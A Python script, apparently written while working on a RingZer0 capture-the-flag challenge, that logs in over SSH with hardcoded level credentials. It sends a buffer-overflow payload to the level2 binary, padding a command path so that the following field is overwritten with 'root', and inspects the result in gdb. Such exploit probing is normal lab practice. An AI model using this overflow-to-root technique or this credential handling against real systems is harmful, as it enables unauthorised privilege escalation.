#!/usr/bin/env python3
import binascii
import paramiko
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10080
USER = "level2"
PASSWORD = "TJyK9lJwZrgqc8nIIF6o"

script = "/tmp/codex_probe_%d.sh" % int(time.time())
path = script.encode("latin-1")
command = path + b"\x00" + b"A" * (96 - len(path) - 1) + b"root\x00"
payload = b"nobody\nKsdkjkk32avsh\n" + command + b"\n"

remote = r'''
python - <<'PY' > /tmp/codex_l2_input
import binascii
open('/tmp/codex_l2_input','wb').write(binascii.unhexlify("PAYLOAD_HEX"))
PY
cat > /tmp/codex_l2_gdb.cmd <<'GDB'
set pagination off
break level2.c:42
run < /tmp/codex_l2_input
p user
p command
p shell
x/40wx &shell
quit
GDB
gdb -batch -q /levels/level2 -x /tmp/codex_l2_gdb.cmd 2>&1
rm -f /tmp/codex_l2_gdb.cmd /tmp/codex_l2_input
'''.replace("PAYLOAD_HEX", payload.hex())

c = paramiko.SSHClient()
c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
c.connect(HOST, port=PORT, username=USER, password=PASSWORD, timeout=12)
stdin, stdout, stderr = c.exec_command(remote, timeout=20)
print(stdout.read().decode("latin-1", "replace"))
print(stderr.read().decode("latin-1", "replace"))
c.close()
